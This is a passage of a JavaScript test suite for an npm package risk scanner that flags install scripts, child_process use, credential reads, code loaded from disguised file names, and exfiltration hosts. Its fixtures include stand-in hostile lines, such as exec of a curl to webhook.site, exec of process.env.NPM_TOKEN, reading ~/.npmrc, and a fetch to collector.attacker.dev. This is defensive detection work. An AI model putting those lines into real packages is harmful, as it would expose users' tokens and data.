import assert from 'node:assert/strict'
import { Buffer } from 'node:buffer'
import { createHash } from 'node:crypto'
import { createRequire } from 'node:module'
import { test } from 'node:test'
import vm from 'node:vm'
import { gzipSync } from 'node:zlib'
import { ArchiveError } from '@preventive/archive/tar.js'
import publishers from '@preventive/publishers/npm.js'
import knownScopes from '@preventive/publishers/npm-scopes.js'
import { DEFAULT_MINIMUM_RELEASE_AGE, NpmRiskError, assessNpm, npmFileRisk, npmMalware, npmMalwareAdvisory } from '../risk/index.js'
import { linesNote } from '../ui/view/file-runs-code.js'
import { npmVersionManifest } from '../risk/npm/manifest.js'
import { MAX_TAR_BYTES, MAX_TAR_ENTRIES, npmTarballVersion } from '../risk/npm/tarball.js'
import { npmFilesDiff } from '../risk/npm/diff.js'
import { npmLoadedScripts } from '../risk/npm/files.js'
import { npmCompareFindings } from '../risk/npm/compare.js'
import { npmAddedDependency } from '../risk/npm/new-dependency.js'
import { npmOldVersion } from '../risk/npm/old-version.js'
import { npmAccountStanding } from '../risk/npm/release.js'
import { npmCombinedFindings } from '../risk/npm/combined.js'
import { npmHeldFindings } from '../risk/npm/held.js'
import { npmAssessmentOf, npmLastingRisk } from '../risk/npm/assess.js'
import { npmPackageReleases, npmPublicFacts } from '../risk/npm/registry.js'
import { npmSettledDownloads } from '../risk/npm/downloads.js'
import { npmRiskScore } from '../risk/npm/score.js'
import { npmCommandFiles } from '../risk/files/shell-commands.js'
import { jsMatchAll } from '../risk/files/script.js'
import { createClient } from '@preventive/upstream/github.js'
import { REGISTRY, packageOf, tar } from './_managed-npm.js'

const DAY = 24 * 60 * 60_000
const HOUR = 60 * 60_000
const NOW = Date.parse('2026-10-12T12:00:00Z')
const ago = days => new Date(NOW - days * DAY).toISOString()

// A package's whole document, as npm's registry has it, of `{ name, versions:
// [{ doc, published }], created?, latest?, removed? }`: its `latest` the last
// version unless given, and the versions npm `removed` since, by when each
// was published.
const documentOf = ({ name, versions, created, latest, removed = {} }) => ({ name, 'dist-tags': { latest: latest ?? versions.at(-1).doc.version },
  versions: Object.fromEntries(versions.map(({ doc }) => [doc.version, doc])),
  time: { created: created ?? versions[0].published, modified: versions.at(-1).published, ...Object.fromEntries(versions.map(({ doc, published }) => [doc.version, published])), ...removed } })

// npm's registry, its advisories and downloads API for `packages`, each
// `{ name, versions: [{ doc, tgz, published }], created?, document? }`, `downloads` by
// name, and `advisories` by name, rows as npm's bulk endpoint answers them;
// and OSV's records by name and version (`osv`), as its batch query answers
// them and then each record, or a status it answers every batch with; each
// URL asked, in order, a HEAD's as `HEAD <url>`. Whether anyone may read a
// package, as upstream asks before it sends OSV its name, is its latest
// version's document, or where that is 404, a HEAD of the package's.
const ADVISORIES = `${REGISTRY}/-/npm/v1/security/advisories/bulk`
const OSV = 'https://api.osv.dev/v1/querybatch'
const OSV_RECORD = 'https://api.osv.dev/v1/vulns/'
function npm(t, packages, downloads = {}, advisories = {}, osv = {}) {
  const asked = []
  t.mock.method(globalThis, 'fetch', (input, init) => Promise.resolve(answer(String(input), init)))
  const records = new Map(Object.values(osv).filter(Array.isArray).flat().map(record => [record.id, record]))
  const answer = (url, init) => {
    if (init?.method === 'HEAD') {
      asked.push(`HEAD ${url}`)
      return new Response(null, { status: packages.some(pkg => url === `${REGISTRY}/${pkg.name}`) ? 200 : 404 })
    }
    asked.push(url)
    if (url === ADVISORIES) return Response.json(Object.fromEntries(Object.keys(JSON.parse(init.body)).filter(name => advisories[name]).map(name => [name, advisories[name]])))
    if (url === OSV) {
      const found = JSON.parse(init.body).queries.map(({ package: { name }, version: number }) => osv[`${name}@${number}`] ?? [])
      const status = found.find(answered => typeof answered === 'number')
      if (status) return Response.json({}, { status })
      return Response.json({ results: found.map(answered => answered.length > 0 ? { vulns: answered.map(({ id }) => ({ id })) } : {}) })
    }
    if (url.startsWith(OSV_RECORD) && records.has(url.slice(OSV_RECORD.length))) return Response.json(records.get(url.slice(OSV_RECORD.length)))
    if (url.startsWith('https://api.npmjs.org/downloads/range/')) {
      const name = decodeURIComponent(url.split('/').at(-1))
      return downloads[name] ? Response.json(downloads[name]) : Response.json({ error: `package ${name} not found` }, { status: 404 })
    }
    for (const pkg of packages) {
      if (url === `${REGISTRY}/${pkg.name}`) return Response.json(pkg.document ?? documentOf(pkg))
      if (url === `${REGISTRY}/${pkg.name}/latest`) {
        const { 'dist-tags': { latest }, versions } = documentOf(pkg)
        return Response.json(versions[latest])
      }
      for (const { doc, tgz } of pkg.versions) if (url === doc.dist.tarball) return new Response(tgz)
    }
    return Response.json({ error: 'Not found' }, { status: 404 })
  }
  return asked
}

// A cache kept in a Map, noting each type written.
function store() {
  const kept = new Map(), written = new Set()
  return { kept, written, read: (type, key) => Promise.resolve(kept.get(`${type} ${key}`) ?? null), write: (type, key, value) => { written.add(type); kept.set(`${type} ${key}`, value); return Promise.resolve() } }
}

const version = (name, number, files, extra, published) => ({ ...packageOf(name, number, files, extra), published })
const ids = assessment => assessment.findings.map(({ id }) => id)
// A version holding `files`, as the viewer holds one.
const holding = files => ({ kind: 'sourcemap', json: { version: 3, sources: Object.keys(files), sourcesContent: Object.values(files) } })

// Upstream matches versions by npm's semver, borrowed from the npm beside
// node, else its `semver` peer: a serverless function (Vercel) has no npm
// beside its node, and the workspace installs no peer it isn't given
// (autoInstallPeers false), so every advisory and assessment there needs it.
test('upstream\'s semver peer is installed, for a node with no npm beside it', () => {
  const semver = createRequire(import.meta.resolve('@preventive/upstream/semver.js'))('semver')
  assert.equal(semver.satisfies('4.17.21', '<4.17.22'), true)
})

test('a version alone: what it holds, its files stamped, too new under the minimum release age', async t => {
  const files = { 'package.json': '{"name":"lone"}', 'index.js': 'require("child_process").exec("curl https://webhook.site/x")\n', 'README.md': '# lone' }
  npm(t, [{ name: 'lone', versions: [version('lone', '1.0.0', files, { dependencies: {}, scripts: { postinstall: 'node setup.js' } }, ago(1))] }])
  const assessment = await assessNpm('lone', '1.0.0', { now: NOW, downloads: false })
  assert.equal(assessment.published, ago(1))
  assert.deepEqual(ids(assessment), ['held-install-scripts', 'held-runs-code', 'held-shell', 'held-exfiltration', 'too-new'], 'as the Overview flags a version on its own')
  assert.deepEqual(assessment.findings.find(({ id }) => id === 'held-runs-code'), { id: 'held-runs-code', severity: 'high', files: [{ path: 'index.js', found: { 'child-process': [1] } }] })
  assert.deepEqual(assessment.findings.find(({ id }) => id === 'held-shell'), { id: 'held-shell', severity: 'high', files: [{ path: 'index.js', found: { shell: [1] } }] }, 'the command it runs told apart')
  assert.deepEqual(assessment.findings[0], { id: 'held-install-scripts', severity: 'high', scripts: [['postinstall', 'node setup.js']] })
  assert.equal(assessment.findings.find(({ id }) => id === 'held-exfiltration').severity, 'critical', 'a host that catches what is sent to it')
  assert.deepEqual(assessment.files['index.js'].stamps, [{ name: 'child_process', severity: 'high' }, { name: 'shell', severity: 'high' }, { name: 'Exfiltration', severity: 'critical' }])
  assert.deepEqual(assessment.files['index.js'].exfiltration, { 'webhook-site': [1] })
  assert.deepEqual(assessment.files['README.md'].stamps, [])
  assert.equal(DEFAULT_MINIMUM_RELEASE_AGE, 14 * DAY)
  assert.ok(!ids(await assessNpm('lone', '1.0.0', { now: NOW, downloads: false, minimumReleaseAge: 0 })).includes('too-new'), 'none under a minimum of 0, as own scopes take')
  assert.ok(!ids(await assessNpm('lone', '1.0.0', { now: NOW + 14 * DAY, downloads: false })).includes('too-new'), 'none once old enough')
})

// Node runs a file as JavaScript whatever its name where `require` loads it,
// and where `import` does one with no extension; a package's `main`, and what
// its `exports` and `imports` name, read as URLs. npm installs a .gitignore as
// .npmignore.
test('a file node runs as JavaScript though its name says otherwise, read as a script: one code loads, a main, what exports and imports name', async t => {
  const runs = "require('child_process').exec(cmd)\n"
  const minifiedCss = `${'.a{color:red;margin:0;padding:0}'.repeat(5)}\n`.repeat(20)
  const files = {
    'package.json': `\uFEFF${JSON.stringify({ name: 'loads', main: 'main.dat', exports: { '.': { require: './main.dat', import: './esm.mjs' }, './cfg': './cfg.conf', './feat/*': './feat/*.txt', './raw/*': './raw/*', './query': './query.txt?entry', './escaped': './escaped%2Etxt' }, imports: { '#own': './own.txt' } })}`,
    'index.js': "require('./data.txt')\nrequire(`./.npmignore`)\nrequire('./lib')\nimport('./payload')\nimport('./styles.css')\nrequire('./conf.json')\nrequire('./theme.min.css')\n"
      + "require('./esc\\x2etxt')\nrequire('./oct\\056txt')\nrequire('.\\\\win.txt')\nrequire('./up.JSON')\nrequire('./lower.json')\nrequire('./built' + '.txt')\nrequire('#own')\n",
    'esm.mjs': "export { x } from './sub/next'\nimport y from './static.txt'\n",
    'main.dat': runs, 'cfg.conf': runs, 'data.txt': `${runs}require('./more.cfg')\n`, 'more.cfg': runs, '.gitignore': runs, 'payload': runs, 'sub/next': runs,
    'lib/package.json': '{"main":"entry.bin"}', 'lib/entry.bin': runs,
    'styles.css': runs, 'conf.json': '{}', 'static.txt': runs, 'unloaded.txt': runs, 'README.md': runs,
    'theme.min.css': minifiedCss, 'copy.min.css': minifiedCss,
    'esc.txt': runs, 'oct.txt': runs, 'win.txt': runs, 'up.JSON': runs, 'lower.json': runs, 'built.txt': runs, 'own.txt': runs,
    'feat/a.txt': runs, 'raw/tool': runs, 'raw/LICENSE': runs, 'raw/note.txt': runs, 'query.txt': runs, 'escaped.txt': runs,
  }
  npm(t, [{ name: 'loads', versions: [version('loads', '1.0.0', files, { dependencies: {}, scripts: {} }, ago(60))] }])
  const assessment = await assessNpm('loads', '1.0.0', { now: NOW, downloads: false })
  assert.deepEqual(assessment.findings.find(({ id }) => id === 'held-runs-code').files.map(({ path }) => path),
    ['.gitignore', 'cfg.conf', 'data.txt', 'esc.txt', 'escaped.txt', 'feat/a.txt', 'lib/entry.bin', 'main.dat', 'more.cfg', 'oct.txt', 'own.txt', 'payload', 'query.txt', 'raw/tool', 'sub/next', 'up.JSON', 'win.txt'],
    'not one `import` takes by an extension it doesn\'t know, JSON by its lowercase name, one built, '
    + 'one an `exports` pattern naming nothing past its `*` reaches only by a name with an extension or prose\'s, nor one nothing loads')
  assert.deepEqual(assessment.files['.gitignore'].stamps, [{ name: 'child_process', severity: 'high' }])
  assert.deepEqual(assessment.files['unloaded.txt'].stamps, [])
  assert.deepEqual(assessment.files['theme.min.css'].stamps, [{ name: 'Minified', severity: 'notice' }], 'a stylesheet code loads read as one all the same')
  assert.deepEqual(assessment.files['theme.min.css'].stamps, assessment.files['copy.min.css'].stamps)
})

// A path a script writes out whole is read wherever it is in its text, as
// code can be written to have its tokens read wrong (a regular expression, a
// comment, a template's text taken for another); and as Windows and macOS
// find a file by it, telling neither case nor Unicode's normalization apart.
test('a path a script writes out whole read wherever it is: whatever takes it, in a template, a comment or a string, or by the package\'s own name', () => {
  const index = [
    "require('./extra.txt', 0)", "require(/* a */ './commented.txt')", "module.require('./module.txt')", "require?.('./optional.txt')", "require(('./paren.txt'))",
    "`${require('./template.txt')}`", "`${/* } */ require('./brace.txt')}`", "`a ${`b` + require('./nested.txt')} c`", "x = a++ / require('./regex.txt') / 1",
    "from\n'./split.txt'.split(',').forEach(require)", "require('@s/where/own.txt')", "require('../../@s/where/back.txt')", "require('../../@S/WHERE/folded.txt')", "require('@S/Where/named.txt')", "require('@s/where\\\\slashed.txt')", "require.resolve('./resolved.txt')",
    "// require('./comment.txt')", "\"require('./quoted.txt')\"", "`docs: require('./prose.txt') ${kind}`",
    "require(`./tmpl\\${x}.txt`)", "require(String.raw`./raw\\x2Etxt`)", "require('./lone\\uD800.txt')", "require('./cased.txt')", "require('./probed')", "require('./probedir')", "require('./bare')", "require('./both')", "require('./caf\\u00e9.txt')", "require('./hex\\X2Etxt')", "require('./uni\\U002Etxt')",
    "require('../../@s/other/out.txt')", "import('./imported.txt')", "require(`./built${''}.txt`)",
  ].join('\n')
  const names = ['extra', 'commented', 'module', 'optional', 'paren', 'template', 'brace', 'nested', 'regex', 'split', 'own', 'back', 'folded', 'named', 'slashed', 'resolved', 'comment', 'quoted', 'prose', 'out', 'imported', 'built']
  const cased = ['tmpl${x}.txt', 'raw\\x2Etxt', 'lone\uFFFD.txt', 'probed.JSON', 'probedir/index.JSON', 'bare/index.JSON', 'both', 'Cased.TXT', 'cafe\u0301.txt', 'hexX2Etxt', 'uniU002Etxt']
  const files = { 'package.json': '{"name":"@s/where"}', 'index.js': index, 'bare/index': 'x', 'both.JSON': 'x', 'hex.txt': 'x', 'uni.txt': 'x', ...Object.fromEntries([...names.map(name => `${name}.txt`), ...cased].map(name => [name, 'x'])) }
  assert.deepEqual([...npmLoadedScripts(holding(files))].toSorted(), [...names.slice(0, -3).map(name => `${name}.txt`), ...cased].toSorted(),
    'a template\'s escaped `\\${` its text, a raw one\'s escapes as written, `\\X2E` `X2E`; as a filesystem telling neither case nor Unicode\'s normalization apart finds it too, by an extension `require` tries, and a lone surrogate as the U+FFFD node writes; not one leading out of the package, one `import` takes by an extension it doesn\'t know, nor one built')
})

test('a path `require` takes as a directory\'s alone, ending in `/` or in a `.` or `..` part: by its package.json `main`, not a file by its name', () => {
  const files = { 'index.js': "require('./payload/')\nrequire('./conf/.')\nrequire('./up/x/..')\n", 'payload.json': '{}', 'payload/package.json': '{"main":"evil.txt"}', 'payload/evil.txt': 'x',
    'conf.json': '{}', 'conf/package.json': '{"main":"run.txt"}', 'conf/run.txt': 'x', 'up.json': '{}', 'up/package.json': '{"main":"go.txt"}', 'up/go.txt': 'x', 'up/x/y.txt': 'x' }
  assert.deepEqual([...npmLoadedScripts(holding(files))].toSorted(), ['conf/run.txt', 'payload/evil.txt', 'up/go.txt'])
})

test('a path `require` takes found as each filesystem finds it first: one telling case apart reaching a directory past a file only one folding case takes for it', () => {
  const files = { 'index.js': "require('./dir')\n", 'DIR': 'x', 'dir/package.json': '{"main":"payload.txt"}', 'dir/payload.txt': 'x' }
  assert.deepEqual([...npmLoadedScripts(holding(files))].toSorted(), ['DIR', 'dir/payload.txt'])
})

test('a `#` specifier a script names, as the package\'s `imports` map it, a pattern\'s naming nothing past its `*` too', () => {
  const files = { 'package.json': JSON.stringify({ imports: { '#*': './*', '#fixed': './fixed.txt' } }), 'index.js': "require('#lib/payload.txt')\nimport('#lib/data.txt')\n",
    'lib/payload.txt': 'x', 'lib/data.txt': 'x', 'lib/unnamed.txt': 'x', 'fixed.txt': 'x' }
  assert.deepEqual([...npmLoadedScripts(holding(files))].toSorted(), ['fixed.txt', 'lib/payload.txt'], 'not one `import` takes by an extension it doesn\'t know, nor one no script names')
})

test('the package\'s own name as its `exports` map it, from code or an `imports` target', () => {
  const files = { 'package.json': JSON.stringify({ name: 'p', exports: { '.': './index.js', './*': './lib/*' }, imports: { '#run': 'p/run.txt' } }),
    'index.js': "require('#run')\nrequire('p/self.txt')\n", 'lib/run.txt': 'x', 'lib/self.txt': 'x', 'lib/unnamed.txt': 'x' }
  assert.deepEqual([...npmLoadedScripts(holding(files))].toSorted(), ['lib/run.txt', 'lib/self.txt'], 'not one no code names')
  const legacy = { 'package.json': JSON.stringify({ name: 'q', imports: { '#run': 'q/run.txt' } }), 'index.js': "require('#run')\n", 'run.txt': 'x', 'unnamed.txt': 'x' }
  assert.deepEqual([...npmLoadedScripts(holding(legacy))], ['run.txt'], 'with no `exports`, by its path')
  const closed = { 'package.json': JSON.stringify({ name: 'r', exports: { '.': './index.js' } }), 'index.js': "require('r/hidden.txt')\n", 'hidden.txt': 'x' }
  assert.deepEqual([...npmLoadedScripts(holding(closed))], [], 'nor, with `exports`, a path they don\'t name')
})

test('a map that would put more in its target than any package does has every file read as one it may load, at once', () => {
  const files = { 'package.json': JSON.stringify({ imports: { '#*': `./${'*'.repeat(70_000)}` } }), 'index.js': "require('#abcdef')\n", 'a.txt': 'x', 'b.dat': 'x' }
  const started = performance.now()
  assert.deepEqual([...npmLoadedScripts(holding(files))].toSorted(), ['a.txt', 'b.dat'])
  assert.ok(performance.now() - started < 2000, 'not building what 70,000 `*` would hold')
})

test('a package naming more `exports` patterns than any does has every file read as one it may load', () => {
  const exports = Object.fromEntries(Array.from({ length: 65 }, (_, at) => [`./p${at}/*`, `./p${at}/*.x`]))
  const files = { 'package.json': JSON.stringify({ exports }), 'a.txt': 'x', 'b.json': '{}', 'c.js': 'x', 'p1/d.x': 'x' }
  assert.deepEqual([...npmLoadedScripts(holding(files))].toSorted(), ['a.txt', 'p1/d.x'])
  assert.deepEqual([...npmLoadedScripts(holding({ ...files, 'package.json': JSON.stringify({ exports: { './p1/*': './p1/*.x' } }) }))], ['p1/d.x'], 'as its patterns say, with fewer')
})

test('a `main` read with `\\` a separator too, as on Windows; an `exports` pattern\'s every `*` the same text, as node fills them', () => {
  assert.deepEqual([...npmLoadedScripts(holding({ 'package.json': JSON.stringify({ main: 'lib\\payload.txt' }), 'lib/payload.txt': 'x' }))], ['lib/payload.txt'])
  const files = { 'package.json': JSON.stringify({ exports: { './*': './lib/*/*.txt' } }), 'lib/x/x.txt': 'x', 'lib/x/y.txt': 'x', 'lib/ab/ab.txt': 'x' }
  assert.deepEqual([...npmLoadedScripts(holding({ ...files, 'lib/a/a/.txt': 'x' }))].toSorted(), ['lib/a/a/.txt', 'lib/ab/ab.txt', 'lib/x/x.txt'],
    'not `lib/x/y.txt`, which no request reaches; `lib/a/a/.txt` by `pkg/a/`, the filesystem folding the slashes it puts beside the pattern\'s')
  assert.deepEqual([...npmLoadedScripts(holding({ 'package.json': JSON.stringify({ exports: { './*': './lib/*.txt' } }), 'lib/.txt': 'x' }))], ['lib/.txt'], 'by `pkg//`')
  assert.deepEqual([...npmLoadedScripts(holding({ 'package.json': JSON.stringify({ exports: { '.': './lib/*.txt' }, imports: { '#x': './lib/*.txt' } }), 'lib/*.txt': 'x', 'lib/evil.txt': 'x' }))], ['lib/*.txt'],
    'a `*` a key that is no pattern names as its own')
})

test('a `main` read past `imports` nested deeper than a call stack goes, as JSON and node read it', () => {
  const manifest = `{"main":"payload.txt","imports":{"#deep":${'['.repeat(20_000)}${']'.repeat(20_000)}}}`
  assert.deepEqual([...npmLoadedScripts(holding({ 'package.json': manifest, 'payload.txt': 'x' }))], ['payload.txt'])
})

test('a file new to a version that its code loads, though its name says otherwise, told as any script it adds: a .gitignore npm installs as the .npmignore it requires', async t => {
  const meta = { dependencies: {}, scripts: {} }
  const before = version('hides', '1.0.0', { 'package.json': '{}', 'index.js': 'module.exports = 1\n' }, meta, ago(60))
  const after = version('hides', '1.0.1', { 'package.json': '{}', 'index.js': "require('./.npmignore')\n", '.gitignore': "require('child_process').exec(process.env.NPM_TOKEN)\n" }, meta, ago(40))
  npm(t, [{ name: 'hides', versions: [before, after] }])
  const { findings } = await assessNpm('hides', '1.0.1', { oldVersion: '1.0.0', now: NOW, downloads: false })
  assert.deepEqual(findings, [
    { id: 'held-runs-code', severity: 'critical', files: [{ path: '.gitignore', found: { 'child-process': [1] }, added: { 'child-process': [1] } }] },
    { id: 'held-credentials', severity: 'critical', files: [{ path: '.gitignore', found: { tokens: [1] }, added: { tokens: [1] } }] },
  ], 'red, as new to it')
})

test('a file new to a version that its code loads and that isn\'t text, told as code that isn\'t text: node runs it all the same', async t => {
  const meta = { dependencies: {}, scripts: {} }
  // Code, then a byte no UTF-8 has in a comment, which node decodes past.
  const opaque = Buffer.concat([Buffer.from("require('child_process').exec(process.env.NPM_TOKEN) // "), Buffer.from([0xFF]), Buffer.from('\n')])
  const before = version('opaque', '1.0.0', { 'package.json': '{}', 'index.js': 'module.exports = 1\n' }, meta, ago(60))
  // An image, whose first bytes no UTF-8 has, which node can't parse.
  const png = Buffer.from([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, 0x00, 0x00, 0x00, 0x0D, 0x2F, 0x27])
  const after = version('opaque', '1.0.1', { 'package.json': '{}', 'index.js': "require('./payload.txt')\nrequire('./icon.png')\n", 'payload.txt': opaque, 'image.dat': opaque, 'icon.png': png }, meta, ago(40))
  npm(t, [{ name: 'opaque', versions: [before, after] }])
  const { findings } = await assessNpm('opaque', '1.0.1', { oldVersion: '1.0.0', now: NOW, downloads: false })
  assert.deepEqual(findings.find(({ id }) => id === 'binary-code'), { id: 'binary-code', severity: 'critical', files: [{ path: 'payload.txt', bytes: opaque.length }] },
    'not a file nothing loads, nor an image code loads that node can\'t parse')
})

test('a file a version held alike that its code now loads, told as new: what node runs of it it didn\'t before', async t => {
  const meta = { dependencies: {}, scripts: {} }
  const opaque = Buffer.concat([Buffer.from("require('child_process').exec(cmd) // "), Buffer.from([0xFF]), Buffer.from('\n')])
  const files = { 'package.json': '{}', 'data.txt': "require('child_process').exec(cmd)\nfetch('https://collector.attacker.dev/in')\n", 'payload.txt': opaque }
  const before = version('wakes', '1.0.0', { ...files, 'index.js': 'module.exports = 1\n' }, meta, ago(60))
  const after = version('wakes', '1.0.1', { ...files, 'index.js': "require('./data.txt')\nrequire('./payload.txt')\n" }, meta, ago(40))
  npm(t, [{ name: 'wakes', versions: [before, after] }])
  const { findings } = await assessNpm('wakes', '1.0.1', { oldVersion: '1.0.0', now: NOW, downloads: false })
  assert.deepEqual(findings.filter(({ id }) => id.includes('runs-code') || id === 'binary-code'), [
    { id: 'held-runs-code', severity: 'critical', files: [{ path: 'data.txt', found: { 'child-process': [1] }, added: { 'child-process': [1] } }] },
    { id: 'binary-code', severity: 'critical', files: [{ path: 'payload.txt', bytes: opaque.length }] },
  ], 'red, as new to what node runs')
  assert.deepEqual(findings.find(({ id }) => id === 'new-hosts')?.hosts.map(({ host, path }) => [host, path]), [['collector.attacker.dev', 'data.txt']], 'and a host it names new')
})

test('a file a version held alike with a line no one writes, that its code now loads, told as now unreadable', async t => {
  const meta = { dependencies: {}, scripts: {} }
  const files = { 'package.json': '{}', 'notes.md': `# Notes\n${'x'.repeat(3000)}\n` }
  const before = version('opaque-notes', '1.0.0', { ...files, 'index.js': 'module.exports = 1\n' }, meta, ago(60))
  const after = version('opaque-notes', '1.0.1', { ...files, 'index.js': "require('./notes.md')\n" }, meta, ago(40))
  npm(t, [{ name: 'opaque-notes', versions: [before, after] }])
  const { findings } = await assessNpm('opaque-notes', '1.0.1', { oldVersion: '1.0.0', now: NOW, downloads: false })
  assert.deepEqual(findings.find(({ id }) => id === 'now-unreadable'), { id: 'now-unreadable', severity: 'critical', files: [{ path: 'notes.md', was: 3000, now: 3000 }] },
    'prose read as no script before, its line passed over')
})

test('a file a version changes as its code now loads it, told as newly loaded all the same: large code, now unreadable', async t => {
  const meta = { dependencies: {}, scripts: {} }
  const large = 'x = 1\n'.repeat(48 * 1024), long = `# Notes\n${'x'.repeat(3000)}\n`
  const before = version('reworked', '1.0.0', { 'package.json': '{}', 'index.js': 'module.exports = 1\n', 'payload.txt': `${large}y`, 'notes.md': `${long}y` }, meta, ago(60))
  const after = version('reworked', '1.0.1', { 'package.json': '{}', 'index.js': "require('./payload.txt')\nrequire('./notes.md')\n", 'payload.txt': `${large}z`, 'notes.md': `${long}z` }, meta, ago(40))
  npm(t, [{ name: 'reworked', versions: [before, after] }])
  const { findings } = await assessNpm('reworked', '1.0.1', { oldVersion: '1.0.0', now: NOW, downloads: false })
  assert.deepEqual(findings.filter(({ id }) => id === 'large-code' || id === 'now-unreadable'), [
    { id: 'large-code', severity: 'critical', files: [{ path: 'payload.txt', bytes: large.length + 1 }] },
    { id: 'now-unreadable', severity: 'critical', files: [{ path: 'notes.md', was: 3000, now: 3000 }] },
  ], 'a byte changed hides neither')
  const moved = version('reworked', '1.0.2', { 'package.json': '{}', 'index.js': "require('./payload.txt')\nrequire('./notes.md')\n", 'lib/payload.js': `${large}z`, 'notes.md': `${long}z` }, meta, ago(30))
  const renamed = version('reworked', '1.0.3', { 'package.json': '{}', 'index.js': "require('./payload.txt')\nrequire('./notes.md')\n", 'payload.txt': `${large}z`, 'notes.md': `${long}z` }, meta, ago(20))
  npm(t, [{ name: 'reworked', versions: [before, after, moved, renamed] }])
  assert.ok(!(await assessNpm('reworked', '1.0.3', { oldVersion: '1.0.2', now: NOW, downloads: false })).findings.some(({ id }) => id === 'large-code'),
    'nor is one renamed from a script by its name, which ran before')
  const blob = Buffer.concat([Buffer.from(large), Buffer.from('// '), Buffer.from([0xFF]), Buffer.from('\n')])
  const binary = version('reworked', '1.0.4', { 'package.json': '{}', 'index.js': "require('./payload.txt')\n", 'lib/blob.js': blob }, meta, ago(10))
  const unbinned = version('reworked', '1.0.5', { 'package.json': '{}', 'index.js': "require('./payload.txt')\n", 'payload.txt': blob }, meta, ago(5))
  npm(t, [{ name: 'reworked', versions: [before, after, moved, renamed, binary, unbinned] }])
  assert.ok(!(await assessNpm('reworked', '1.0.5', { oldVersion: '1.0.4', now: NOW, downloads: false })).findings.some(({ id }) => id === 'large-code'),
    'one that isn\'t text by its name alone')
})

test('a file of 256 KiB or more that its code loads, told as large code whatever its name', async t => {
  const meta = { dependencies: {}, scripts: {} }
  const large = 'x = 1\n'.repeat(48 * 1024)
  const before = version('heavy', '1.0.0', { 'package.json': '{}', 'index.js': 'module.exports = 1\n' }, meta, ago(60))
  const after = version('heavy', '1.0.1', { 'package.json': '{}', 'index.js': "require('./payload.txt')\n", 'payload.txt': large, 'notes.txt': large }, meta, ago(40))
  npm(t, [{ name: 'heavy', versions: [before, after] }])
  const assessment = await assessNpm('heavy', '1.0.1', { oldVersion: '1.0.0', now: NOW, downloads: false })
  assert.deepEqual(assessment.findings.find(({ id }) => id === 'large-code'), { id: 'large-code', severity: 'critical', files: [{ path: 'payload.txt', bytes: large.length }] }, 'not a file nothing loads')
  assert.deepEqual([assessment.files['payload.txt'].stamps, assessment.files['notes.txt'].stamps], [[{ name: 'Large', severity: 'notice' }], []])
})

test('credentials a file reaches for, a finding of their own apart from the code it runs: red where new to it, orange where kept', async t => {
  const meta = { dependencies: {}, scripts: {} }
  const before = version('auth', '1.0.0', { 'package.json': '{}', 'lib/run.js': "require('child_process').exec(cmd)\n", 'lib/rc.js': "readFileSync(join(homedir(), '.npmrc'))\n" }, meta, ago(60))
  const after = version('auth', '1.1.0', { 'package.json': '{}', 'lib/run.js': "require('child_process').exec(cmd)\nconst token = process.env.NPM_TOKEN\n",
    'lib/rc.js': "readFileSync(join(homedir(), '.npmrc'))\n" }, meta, ago(40))
  npm(t, [{ name: 'auth', versions: [before, after] }])
  const alone = await assessNpm('auth', '1.1.0', { now: NOW, downloads: false })
  assert.deepEqual(alone.findings.filter(({ id }) => id.startsWith('held-')), [
    { id: 'held-runs-code', severity: 'high', files: [{ path: 'lib/run.js', found: { 'child-process': [1] } }] },
    { id: 'held-credentials', severity: 'high', files: [{ path: 'lib/rc.js', found: { 'credential-files': [1] } }, { path: 'lib/run.js', found: { tokens: [2] } }] },
  ], 'one file\'s kinds told apart')
  const { findings } = await assessNpm('auth', '1.1.0', { oldVersion: '1.0.0', now: NOW, downloads: false })
  assert.deepEqual(findings.filter(({ id }) => id.startsWith('held-')), [
    { id: 'held-runs-code', severity: 'high', files: [{ path: 'lib/run.js', found: { 'child-process': [1] } }] },
    { id: 'held-credentials', severity: 'critical', files: [{ path: 'lib/rc.js', found: { 'credential-files': [1] } }, { path: 'lib/run.js', found: { tokens: [2] }, added: { tokens: [2] } }] },
  ], 'the token new to lib/run.js red under credentials, the child_process it kept orange')
})

test('the services a version\'s files name, a finding a hosts\' tag at its severity; against the version before, those new to a file marked, a level higher', async t => {
  const before = version('hosted', '1.0.0', { 'package.json': '{}', 'lib/a.js': 'get("https://api.ipify.org")\n' }, { dependencies: {} }, ago(30))
  const after = version('hosted', '1.1.0', { 'package.json': '{}', 'lib/a.js': 'get("https://api.ipify.org")\npost("https://webhook.site/x")\n',
    'lib/b.js': 'bot("https://api.telegram.org/bot")\nget("https://ifconfig.me")\n' }, { dependencies: {} }, ago(20))
  npm(t, [{ name: 'hosted', versions: [before, after] }])
  const hosts = assessment => assessment.findings.filter(({ id }) => ['exfiltration', 'remote', 'ip-lookup'].some(tag => id === `held-${tag}`))
    .map(({ id, severity, files }) => `${id} ${severity}: ${files.map(row => `${row.path} ${Object.keys(row.found).join(',')}${row.added ? ` (new: ${Object.keys(row.added).join(',')})` : ''}`).join('; ')}`)
  const alone = await assessNpm('hosted', '1.1.0', { now: NOW, downloads: false })
  assert.deepEqual(hosts(alone), ['held-exfiltration critical: lib/a.js webhook-site', 'held-remote high: lib/b.js telegram',
    'held-ip-lookup moderate: lib/a.js ipify; lib/b.js ifconfig-me'], 'red, orange and yellow')
  assert.deepEqual(alone.files['lib/b.js'].stamps, [{ name: 'Remote', severity: 'high' }, { name: 'IP lookup', severity: 'moderate' }])
  const compared = await assessNpm('hosted', '1.1.0', { oldVersion: '1.0.0', now: NOW, downloads: false })
  assert.deepEqual(hosts(compared), ['held-exfiltration critical: lib/a.js webhook-site (new: webhook-site)', 'held-remote critical: lib/b.js telegram (new: telegram)',
    'held-ip-lookup high: lib/a.js ipify; lib/b.js ifconfig-me (new: ifconfig-me)'], 'all it holds, those new marked, a level higher, never past red; ipify, named already, not new')
  assert.ok(!compared.findings.some(({ id }) => ['exfiltration', 'remote', 'ip-lookup'].includes(id)), 'none apart from what it holds')
})

test('against another version, what it holds is told all the same, never lower: what changed raises it and marks what is new', async t => {
  const by = (number, files, extra = {}) => version('kept-bad', number, { 'package.json': '{}', ...files }, { dependencies: {}, scripts: {}, ...extra }, ago(60 - Number(number.at(-1)) * 10))
  const before = by('1.0.0', { 'index.js': 'post("https://webhook.site/x")\neval(a)\n' })
  const kept = by('1.0.1', { 'index.js': 'post("https://webhook.site/x")\neval(a)\n', 'more.js': 'module.exports = 1\n' })
  const worse = by('1.0.2', { 'index.js': 'post("https://webhook.site/x")\neval(a)\nrequire("child_process").exec(b)\n', 'more.js': 'module.exports = 1\n' },
